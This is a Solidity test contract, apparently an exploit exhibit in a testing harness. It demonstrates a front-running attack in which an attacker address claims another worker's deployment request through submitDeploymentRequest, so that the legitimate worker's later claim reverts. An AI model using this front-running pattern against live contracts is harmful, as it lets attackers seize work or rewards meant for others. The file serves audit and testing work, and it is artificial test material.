// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L10_r1 is ExhibitHarness {
    address constant LEGIT = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    string constant PROPOSAL = "proposal";
    string constant URL = "https://example.com";

    function _register(address w) private {
        vm.prank(w);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function _createReq(bytes32 pid) private returns (bytes32 req) {
        req = blueprint.createProjectIDAndDeploymentRequest(pid, PROPOSAL, URL);
    }

    function _claimProbe(string memory label, address who, bytes32 pid, bytes32 req)
        private
        returns (bool)
    {
        vm.prank(who);
        return _probe(
            label,
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid, req))
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _register(LEGIT);
        _register(ATTACKER);

        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 reqA = _createReq(pidA);
        bool okBefore = _claimProbe("legitWorkerClaim", LEGIT, pidA, reqA);
        assertTrue(okBefore, "legit claim before failed");

        bytes32 pidB = bytes32(uint256(0xB2));
        bytes32 reqB = _createReq(pidB);

        vm.prank(ATTACKER);
        bool attacked = blueprint.submitDeploymentRequest(pidB, reqB);
        assertTrue(attacked, "attacker claim failed");

        bool okAfter = _claimProbe("legitWorkerClaim", LEGIT, pidB, reqB);
        assertFalse(okAfter, "legit claim after should revert");
    }
}
